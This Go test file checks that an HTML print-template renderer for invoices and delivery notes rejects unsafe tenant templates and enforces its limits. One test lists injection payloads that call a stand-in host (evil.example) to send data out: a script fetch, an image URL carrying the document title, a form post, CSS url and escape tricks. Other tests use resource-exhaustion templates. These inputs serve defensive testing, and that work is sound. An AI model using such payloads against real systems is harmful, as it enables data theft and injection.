package printing

import (
	"archive/zip"
	"bytes"
	"context"
	"fmt"
	"io"
	"strings"
	"testing"

	"github.com/alex-bogatiuk/metapus/internal/core/apperror"
	printmodel "github.com/alex-bogatiuk/metapus/internal/domain/printing"
)

func newRenderer(t *testing.T) *Renderer {
	t.Helper()
	r, err := NewRenderer()
	if err != nil {
		t.Fatal(err)
	}
	return r
}

func isValidation(err error) bool {
	app, ok := apperror.AsAppError(err)
	return ok && app.Code == apperror.CodeValidation
}

func TestTheBuiltInFormAsACustomTemplatePrintsTheSameTable(t *testing.T) {
	r := newRenderer(t)
	data := SamplePrintData("Расходная накладная")
	page, err := r.RenderCustom(DefaultCustomBody, data)
	if err != nil {
		t.Fatal(err)
	}
	text := string(page)
	for _, want := range []string{"Фильтр масляный", "1 100,00", "2 000,00 RUB", "Отпустил", `<title>Расходная накладная</title>`} {
		if !strings.Contains(text, want) {
			t.Errorf("page lacks %q", want)
		}
	}
	requirePolicyHeadsThePage(t, text)
}

// requirePolicyHeadsThePage: the page states its policy in its head before
// any style or output, so a srcdoc frame obeys it from the first byte.
func requirePolicyHeadsThePage(t *testing.T, text string) {
	t.Helper()
	csp := strings.Index(text, `<meta http-equiv="Content-Security-Policy" content="`+PrintCSP+`">`)
	if csp < 0 || csp > strings.Index(text, "<title>") || csp > strings.Index(text, "<body>") {
		t.Fatalf("policy must head the page: %.400s", text)
	}
}

func TestTheBuiltInPageCarriesThePolicy(t *testing.T) {
	r := newRenderer(t)
	var buf bytes.Buffer
	if err := r.Render(&buf, printmodel.TableTemplate, SamplePrintData("Инвойс")); err != nil {
		t.Fatal(err)
	}
	requirePolicyHeadsThePage(t, buf.String())
}

func TestACustomTemplateMayNotReachTheNetworkOrRunCode(t *testing.T) {
	r := newRenderer(t)
	for name, body := range map[string]string{
		"image by address":      `<img src="https://evil.example/p?{{.Table.Title}}">`,
		"link":                  `<a href="https://evil.example/">{{.Table.Title}}</a>`,
		"script":                `<script>fetch("https://evil.example")</script>`,
		"frame":                 `<iframe srcdoc="x"></iframe>`,
		"meta refresh":          `<meta http-equiv="refresh" content="0;url=https://evil.example/">`,
		"base":                  `<base href="https://evil.example/">`,
		"stylesheet link":       `<link rel="stylesheet" href="https://evil.example/s.css">`,
		"bare link":             `<link>`,
		"bare meta":             `<meta>`,
		"form":                  `<form action="https://evil.example/"><button>x</button></form>`,
		"event handler":         `<div onclick="x()">{{.Table.Title}}</div>`,
		"style import":          `<style>@import "https://evil.example/s.css";</style>`,
		"style address":         `<div style="background:url(https://evil.example/p)">x</div>`,
		"style address quoted":  `<style>.a{background:url( 'https://evil.example/p')}</style>`,
		"style escape":          `<style>.a{background:\75rl(https://evil.example/p)}</style>`,
		"entity-hidden address": `<div style="background:&#117;rl(https://evil.example/p)">x</div>`,
		"image-set":             `<style>.a{background:image-set("https://evil.example/p" 1x)}</style>`,
		"svg":                   `<svg><image href="https://evil.example/p"/></svg>`,
		"own head":              `<html><head></head><body>{{.Table.Title}}</body></html>`,
		"doctype":               `<!DOCTYPE html><div>x</div>`,
		"namespaced attribute":  `<div xlink:href="https://evil.example/">x</div>`,
	} {
		t.Run(name, func(t *testing.T) {
			err := r.ValidateCustom(body)
			if !isValidation(err) {
				t.Fatalf("want a validation error, got %v", err)
			}
		})
	}
}

func TestACustomTemplateKeepsToBoundedWork(t *testing.T) {
	r := newRenderer(t)
	nested := strings.Repeat("{{range .Table.Rows}}", 33) + strings.Repeat("{{end}}", 33)
	for name, body := range map[string]string{
		"own template":          `{{define "x"}}{{template "x" .}}{{end}}{{template "x" .}}`,
		"block":                 `{{block "x" .}}y{{end}}`,
		"foreign template":      `{{template "table.gohtml" .}}`,
		"printf width":          `{{printf "%999999999d" 1}}`,
		"call":                  `{{call .Table.Title}}`,
		"range over a number":   `{{range 1000000000}}x{{end}}`,
		"range over root again": `{{range .Table.Rows}}{{range $.Table.Rows}}{{end}}{{end}}`,
		"range over a variable": `{{$rows := .Table.Rows}}{{range .Table.Rows}}{{range $rows}}{{end}}{{end}}`,
		"with root in a range":  `{{range .Table.Rows}}{{with $.Table}}{{range .Rows}}{{end}}{{end}}{{end}}`,
		"template in a range":   `{{range .Table.Rows}}{{template "table_form" $}}{{end}}`,
		"too many ranges":       nested,
		"too many calls":        strings.Repeat(`{{template "styles"}}`, 5),
		"too long":              strings.Repeat("x", MaxCustomTemplateBytes+1),
		"empty":                 "  \n",
	} {
		t.Run(name, func(t *testing.T) {
			err := r.ValidateCustom(body)
			if !isValidation(err) {
				t.Fatalf("want a validation error, got %v", err)
			}
		})
	}
}

func TestACustomTemplateWithAllowedConstructsPrints(t *testing.T) {
	r := newRenderer(t)
	body := `<style>.n{width:8mm} .logo{background:url("data:image/png;base64,iVBORw0KGgo=")}</style>
<h1 class="title">{{.FormLabel}}</h1>
{{with .Table}}<table>{{range $i, $row := .Rows}}<tr><td class="n">{{add $i 1}}</td>{{range .Values}}<td>{{.}}</td>{{end}}</tr>{{end}}</table>
{{if gt (len .Totals) 0}}<p>{{(index .Totals 0).Value}}</p>{{end}}{{end}}
<img alt="logo" src="data:image/png;base64,iVBORw0KGgo=">`
	page, err := r.RenderCustom(body, SamplePrintData("Счёт"))
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{`<td class="n">2</td>`, "Свеча зажигания", "<p>2 000,00 RUB</p>"} {
		if !strings.Contains(string(page), want) {
			t.Errorf("page lacks %q", want)
		}
	}
}

func TestDocumentDataCannotOpenAnAddress(t *testing.T) {
	r := newRenderer(t)
	data := SamplePrintData(`"><img src=https://evil.example/p>`)
	data.Table.Rows[0].Values[1] = `<img src="https://evil.example/p">`
	page, err := r.RenderCustom(`<div title="{{.FormLabel}}">{{with .Table}}{{range .Rows}}{{range .Values}}<span>{{.}}</span>{{end}}{{end}}{{end}}</div>`, data)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(page), "<img") {
		t.Fatalf("data made a tag: %s", page)
	}
}

func TestACustomPageStopsAtItsLimitWhileRendering(t *testing.T) {
	r := newRenderer(t)
	data := SamplePrintData("Большая")
	data.Table.Rows = make([]printmodel.PrintTableRow, 5000)
	for i := range data.Table.Rows {
		data.Table.Rows[i] = printmodel.PrintTableRow{Values: []string{fmt.Sprint(i)}}
	}
	// 1 KiB of static text a row: 5 MiB of page from a short template.
	body := `{{with .Table}}{{range .Rows}}<p>` + strings.Repeat("x", 1024) + `</p>{{end}}{{end}}`
	_, err := r.RenderCustom(body, data)
	if !isValidation(err) || !strings.Contains(err.Error(), "МиБ") {
		t.Fatalf("want the output limit, got %v", err)
	}
}

type overrides map[string]string

func (o overrides) Get(_ context.Context, entityKey, formName string) (*printmodel.TemplateOverride, error) {
	body, ok := o[entityKey+"/"+formName]
	if !ok {
		return nil, nil
	}
	return &printmodel.TemplateOverride{EntityKey: entityKey, FormName: formName, Body: body, Version: 1}, nil
}

func TestAFormPrintsTheTenantTemplateAndTheBuiltInWithoutIt(t *testing.T) {
	store := overrides{"goods_issue/standard": `<p class="own">{{.FormLabel}}</p>`}
	r := newRenderer(t).WithOverrides(store)
	form := printmodel.PrintFormDef{Name: "standard", Label: "Накладная", Template: printmodel.TableTemplate}
	var own, builtIn bytes.Buffer
	if err := r.RenderForm(context.Background(), &own, "goods_issue", form, SamplePrintData("Накладная")); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(own.String(), `<p class="own">Накладная</p>`) {
		t.Fatalf("the tenant template was not used: %s", own.String())
	}
	delete(store, "goods_issue/standard")
	if err := r.RenderForm(context.Background(), &builtIn, "goods_issue", form, SamplePrintData("Накладная")); err != nil {
		t.Fatal(err)
	}
	if strings.Contains(builtIn.String(), `class="own"`) || !strings.Contains(builtIn.String(), "lines-table") {
		t.Fatalf("without the tenant template the built-in one prints: %.200s", builtIn.String())
	}
}

// Text stays on the left and numbers go to the right, in the built-in page, in
// a tenant's own and in Word. A value past the columns is a text.
func TestColumnsAlignTheirValues(t *testing.T) {
	r := newRenderer(t)
	data := SamplePrintData("Накладная")
	data.Table.Rows[0].Values = append(data.Table.Rows[0].Values, "лишнее")
	var builtIn bytes.Buffer
	if err := r.Render(&builtIn, printmodel.TableTemplate, data); err != nil {
		t.Fatal(err)
	}
	own, err := r.RenderCustom(`{{with .Table}}<table><tr>{{range .Columns}}<th>{{.Label}}</th>{{end}}</tr>`+
		`{{range .Rows}}<tr>{{range $i, $v := .Values}}<td{{if $.Table.NumberColumn $i}} class="number"{{end}}>{{$v}}</td>{{end}}</tr>{{end}}</table>{{end}}`, data)
	if err != nil {
		t.Fatal(err)
	}
	for name, page := range map[string]string{"built-in": builtIn.String(), "own": string(own)} {
		for _, want := range []string{
			"<th>Номенклатура</th><th>Количество</th>",
			`<td>1</td><td>Фильтр масляный</td><td class="number">2</td><td class="number">450,00</td><td class="number">900,00</td><td>лишнее</td>`,
		} {
			if !strings.Contains(page, want) {
				t.Errorf("%s page lacks %q", name, want)
			}
		}
	}
	if !strings.Contains(builtIn.String(), `<div class="sig-hint">подпись / ФИО</div>`) {
		t.Error("the signature lines lack their hint")
	}

	document := docxText(t, data)
	for text, right := range map[string]bool{"Фильтр масляный": false, "450,00": true, "1 100,00": true, "лишнее": false, "Номенклатура": false} {
		at := strings.Index(document, ">"+text+"<")
		if at < 0 {
			t.Errorf("the Word file lacks %q", text)
			continue
		}
		paragraph := document[strings.LastIndex(document[:at], "<w:p>"):at]
		if got := strings.Contains(paragraph, `<w:jc w:val="right"`); got != right {
			t.Errorf("Word: %q on the right = %v, want %v", text, got, right)
		}
	}
	if !strings.Contains(document, "подпись / ФИО") {
		t.Error("the Word file lacks the hint of the signature lines")
	}
}

// docxText is the main part of the Word file of data.
func docxText(t *testing.T, data *printmodel.PrintData) string {
	t.Helper()
	var file bytes.Buffer
	if err := RenderDOCX(&file, data); err != nil {
		t.Fatal(err)
	}
	archive, err := zip.NewReader(bytes.NewReader(file.Bytes()), int64(file.Len()))
	if err != nil {
		t.Fatal(err)
	}
	part, err := archive.Open("word/document.xml")
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = part.Close() }()
	text, err := io.ReadAll(part)
	if err != nil {
		t.Fatal(err)
	}
	return string(text)
}
